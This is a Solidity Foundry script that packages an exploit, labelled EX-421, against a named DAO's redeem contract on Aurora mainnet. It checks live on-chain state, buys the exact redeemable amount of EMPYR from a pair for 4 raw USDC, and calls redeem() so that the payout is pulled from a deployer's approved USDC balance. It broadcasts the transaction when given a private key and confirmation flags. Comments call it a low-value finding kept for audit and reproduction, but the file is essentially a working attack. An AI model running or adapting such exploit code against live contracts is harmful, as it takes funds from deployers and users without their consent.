// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IPairX {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}
interface IRedeemX {
    function redeem() external;
}

/// @title EX-421 guarded execution package (Empyrean DAO, Aurora mainnet chainId 1313161554)
/// @notice DEFAULT IS DRY-RUN / PREFLIGHT ONLY. Broadcasting requires run.sh --broadcast AND
///         CONFIRM_BROADCAST=YES_BROADCAST_EX421 AND PRIVATE_KEY from env. No key is stored in files.
/// @dev NO-GO finding (max gross $0.06996); this package is for audit/reproduction only.
contract Ex421Redeem is Script {
    address constant USDC    = 0xB12BFcA5A55806AaF64E99521918A4bf0fC40802;
    address constant EMPYR   = 0xE9F226a228Eb58d408FdB94c3ED5A18AF6968fE1;
    address constant TLP     = 0x6e46c69FE35eF5BB78D7f35d92645C74245a6567;
    address constant RD4     = 0x134DADF075cB331f22934D318D5D463C9c0Fb932;
    address constant DEPLOYER = 0xD6b8CB253FD756c9f8570b07867968E336d39619;

    bytes32 constant RD4_HASH = 0xdf081dfc6c8c15eb213c0074c3945969cf3a70b4c20a044800e68acde830c7a6;
    uint256 constant PIN_BLOCK = 231435955;
    uint256 constant MULT = 1_400_142_262_470_753_400;
    uint256 constant DEP_USDC_EXPECTED = 69_978;

    function _swapMath(uint256 amountOut, uint112 r0, uint112 r1) internal pure returns (uint256) {
        return (uint256(r0) * amountOut * 1000) / ((uint256(r1) - amountOut) * 997) + 1;
    }

    function _preflight() internal view returns (address sender, uint256 maxEmpr) {
        require(block.chainid == 1313161554, "EX421: chainId must be 1313161554 (Aurora)");
        require(keccak256(RD4.code) == RD4_HASH, "EX421: RD4 codehash changed");
        require(uint256(vm.load(RD4, bytes32(uint256(4)))) == MULT, "EX421: RD4 multiplier changed/disabled");
        require(IERC20X(USDC).balanceOf(DEPLOYER) == DEP_USDC_EXPECTED, "EX421: deployer USDC balance changed/drained");
        require(IERC20X(USDC).allowance(DEPLOYER, RD4) >= DEP_USDC_EXPECTED, "EX421: allowance revoked");
        (uint112 r0, uint112 r1,) = IPairX(TLP).getReserves();
        require(r0 == 78_806 && r1 == 1_211_775_817_488, "EX421: TLP reserves changed");
        maxEmpr = (((DEP_USDC_EXPECTED + 1) * 1e21) - 1) / MULT;
        while (maxEmpr * MULT / 1e21 > DEP_USDC_EXPECTED) maxEmpr -= 1;
        while ((maxEmpr + 1) * MULT / 1e21 <= DEP_USDC_EXPECTED) maxEmpr += 1;
        require(maxEmpr * MULT / 1e21 == DEP_USDC_EXPECTED, "EX421: payout math mismatch");
        require(_swapMath(maxEmpr, r0, r1) == 4, "EX421: exact-out no longer costs 4 raw USDC");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        if (pk != 0) sender = vm.addr(pk);
        else sender = vm.envOr("SENDER", address(0xBEEF));
    }

    function run() external {
        (address sender, uint256 maxEmpr) = _preflight();
        bool preflightOnly = vm.envOr("EX421_PREFLIGHT_ONLY", false);
        console2.log("EX421 chainId", block.chainid);
        console2.log("EX421 block", block.number, "pin", PIN_BLOCK);
        console2.log("EX421 deployer USDC", DEP_USDC_EXPECTED);
        console2.log("EX421 max EMPYR exact-in raw", maxEmpr);
        console2.log("EX421 expected payout raw USDC", maxEmpr * MULT / 1e21);
        console2.log("EX421 expected net raw USDC (after 4 raw swap)", maxEmpr * MULT / 1e21 - 4);
        console2.log("EX421 sender", sender);
        if (preflightOnly) {
            console2.log("EX421 preflight-only OK (no tx signed or sent)");
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        require(sender == vm.addr(pk), "EX421: SENDER mismatch");
        require(IERC20X(USDC).balanceOf(sender) >= 4, "EX421: sender needs >=4 raw USDC.e");
        uint256 balBefore = IERC20X(USDC).balanceOf(sender);
        vm.startBroadcast(pk);
        IERC20X(USDC).transfer(TLP, 4);
        IPairX(TLP).swap(0, maxEmpr, sender, "");
        IERC20X(EMPYR).approve(RD4, type(uint256).max);
        IRedeemX(RD4).redeem();
        vm.stopBroadcast();
        uint256 balAfter = IERC20X(USDC).balanceOf(sender);
        require(balAfter > balBefore, "EX421: no profit");
        console2.log("EX421 done: sender USDC before/after", balBefore, balAfter);
        console2.log("EX421 net raw gain", balAfter - balBefore);
    }
}
